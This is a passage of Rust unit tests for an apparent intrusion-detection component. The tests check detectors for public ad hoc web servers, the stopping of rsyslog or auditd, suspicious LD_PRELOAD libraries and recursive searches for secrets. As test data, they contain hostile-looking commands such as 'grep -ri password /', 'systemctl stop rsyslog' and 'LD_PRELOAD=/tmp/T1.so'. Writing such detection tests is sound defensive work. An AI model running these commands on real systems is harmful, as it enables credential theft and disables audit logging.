        assert_eq!(archive_target("zip -r -q /var/backups/c.zip /etc").as_deref(), Some("/var/backups/c.zip"));
        assert_eq!(archive_target("7z a -pX /var/backups/d.7z /etc").as_deref(), Some("/var/backups/d.7z"));
        // adhoc_webserver: loopback only is not reachable from outside (trial phase: php8.3 -S 127.0.0.1:8100 …)
        for c in ["php8.3 -S 127.0.0.1:8100 /srv/app/server.php", "php -S localhost:8000 -t public", "php -S [::1]:8080", "python3 -m http.server 8000 --bind 127.0.0.1",
            "python3 -m http.server -b 127.0.0.1 9000", "busybox httpd -f -p 127.0.0.1:8080 -h /srv/x"] {
            assert!(exfil(c).is_none(), "{c}");
        }
        for c in ["php -S 0.0.0.0:8080", "php8.3 -S 203.0.113.9:80", "python3 -m http.server 9090", "python3 -m http.server --bind 0.0.0.0 80",
            "python3 -m http.server -b 127.0.0.1 -b 0.0.0.0", "busybox httpd -f -p 8080", "php -S 127.0.0.1.evil.example:80"] {
            assert_eq!(exfil(c).map(|x| x.0), Some("adhoc_webserver"), "{c}");
        }
        // defense_impairment: reload/reopen signals of logrotate (rsyslog-rotate) are no stop – variants of the same call
        for c in ["systemctl kill -s HUP rsyslog.service", "/usr/bin/systemctl kill -s HUP --kill-whom=main rsyslog.service", "systemctl kill --kill-who=main -s HUP rsyslog.service",
            "systemctl kill -sHUP rsyslog", "systemctl kill --signal=SIGHUP rsyslog.service", "sh -c systemctl kill -s HUP rsyslog.service", "/bin/sh /usr/lib/rsyslog/rsyslog-rotate"] {
            assert!(impairment(c).is_none(), "{c}");
        }
        for c in ["systemctl kill rsyslog.service", "systemctl kill -s KILL rsyslog.service", "systemctl stop rsyslog", "systemctl kill -s TERM auditd"] {
            assert!(impairment(c).is_some(), "{c}");
        }
    }

    #[test]
    fn preloaded_libraries() {
        for e in ["/tmp/T.so", "/dev/shm/x.so", "/home/anna/.cache/l.so", "./x.so", "/var/www/html/wp-content/uploads/a.so", "/opt/app/.hidden/x.so"] {
            assert!(suspicious_preload(e), "{e}");
        }
        // bare names come from the system library paths; system libraries are root-owned; $LIB tokens
        for e in ["", "libjemalloc.so.2", "libfakeroot-sysv.so", "/usr/$LIB/libgtk3-nocsd.so.0", "/does/not/exist/on/this/host.so", "/usr/bin/env", "/bin/sh"] {
            assert!(!suspicious_preload(e), "{e}");
        }
        assert_eq!(preload_findings("sh -c LD_PRELOAD=/tmp/T1.so ls").map(|x| x.1), Some("/tmp/T1.so".into()));
        assert_eq!(preload_findings("LD_AUDIT='/dev/shm/a.so'").map(|x| x.0), Some("LD_AUDIT".into()));
        assert_eq!(preload_findings("LD_PRELOAD='libeatmydata.so /var/tmp/x.so'").map(|x| x.1), Some("/var/tmp/x.so".into()));
        assert!(preload_findings("LD_PRELOAD=libjemalloc.so.2 ./server --port 80").is_none(), "only the value, not the program after it");
        assert!(preload_findings("ls -la /tmp").is_none());
    }

    #[test]
    fn recursive_secret_search() {
        for c in ["grep -ri password /", "grep -R -i 'api_key' /etc", "egrep -rl passw|secret /home", "rg -i token ~", "grep --recursive -n secret /var/",
            "find / -type f -exec grep -l password {} +"] {
            assert!(secret_grep(c), "{c}");
            assert_eq!(credential_hunt(c).map(|x| x.0), Some("medium"), "{c}");
        }
        // one application's folder, not recursive, or no secret word
        for c in ["grep -r password /etc/nginx", "grep -ri password /var/www/shop", "grep password /etc/passwd", "grep -r TODO /", "rg -i error /var/log/nginx",
            "grep -rn listen /etc/nginx/sites-enabled/", "find /var/www -name '*.php' -exec grep -l eval {} +"] {
            assert!(!secret_grep(c), "{c}");
        }
    }
}
